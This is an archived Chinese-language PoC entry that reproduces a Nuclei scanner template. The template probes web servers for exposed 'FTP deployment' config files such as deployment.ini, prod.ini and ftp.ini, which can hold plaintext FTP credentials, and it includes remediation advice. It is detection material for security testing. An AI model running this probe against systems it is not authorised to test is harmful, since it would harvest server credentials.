---
title: 'deployment-ini: FTP Deployment Config File - Exposure'
cve: ''
severity: 中危
type: ''
vendor: dg
product: deployment ini
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/deployment-ini.yaml
biupoc_url: https://poc.biu.life/ti/B66aI8pwMQrfhmFQFOQuINahWhp0oc9B2R2klfJH2VcB1nzP8xxpcPCVTbYn0UoxFGM6AMnDqEdfesCW5QJOMfRJyIBTLg
references:
- https://www.scribd.com/document/750003702/nykaa
- https://docs.ifs.com/techdocs/Foundation1/020_installation/500_references/010_ifs_configuration_builder/060_files_desc/010_deploy_ini/
- https://support.icompaas.com/support/solutions/articles/62000219921-ensure-ftp-deployments-are-disabled
- https://hub.prowler.com/check/app_ftp_deployment_disabled
- https://learn.microsoft.com/en-us/azure/app-service/deploy-ftp
---

# deployment-ini: FTP Deployment Config File - Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/B66aI8pwMQrfhmFQFOQuINahWhp0oc9B2R2klfJH2VcB1nzP8xxpcPCVTbYn0UoxFGM6AMnDqEdfesCW5QJOMfRJyIBTLg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：deployment ini
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Config file for "FTP deployment" utility usually contains server's FTP credentials in plain text.

## PoC

```yaml
id: deployment-ini

info:
  name: FTP Deployment Config File - Exposure
  author: Michal Mikolas (nanuqcz)
  severity: medium
  description: |
    Config file for "FTP deployment" utility usually contains server's FTP credentials in plain text.
  remediation: |
    Delete the config file from server & add it to `ignore` section of the deployment file. Or block access to the file using `.htaccess` on the server.
  reference:
    - https://github.com/dg/ftp-deployment
  metadata:
    max-request: 12
    vendor: dg
    product: "ftp-deployment"
  tags: config,exposure,dg,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}{{paths}}"
    payloads:
      paths:
        - "/deployment.ini"
        - "/deploy.ini"
        - "/production.ini"
        - "/prod.ini"
        - "/deployment.production.ini"
        - "/deployment.prod.ini"
        - "/deploy.production.ini"
        - "/deploy.prod.ini"
        - "/server.ini"
        - "/ftp.ini"
        - "/ftps.ini"
        - "/sftp.ini"

    stop-at-first-match: true

    matchers:
      - type: regex
        regex:
          - "^remote\\s*=\\s*"
          - '^\[(.*?)\]$'
        condition: and
# digest: 4b0a00483046022100f60b578b6f2487bf414be9fa5b6c83d479cb336bc18ba31b26c6ad5f5bbe6c8b022100fe77789c7df63752d947d1c4911faa7e2912e30fcda1053b6ae595171ac42176:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_deployment-ini-ftp-deployment-config-file-exposure.yaml`](../../pocs/2025/2025_deployment-ini-ftp-deployment-config-file-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/deployment-ini.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://docs.ifs.com/techdocs/Foundation1/020_installation/500_references/010_ifs_configuration_builder/060_files_desc/010_deploy_ini/
- https://support.icompaas.com/support/solutions/articles/62000219921-ensure-ftp-deployments-are-disabled
- https://hub.prowler.com/check/app_ftp_deployment_disabled
- https://learn.microsoft.com/en-us/azure/app-service/deploy-ftp
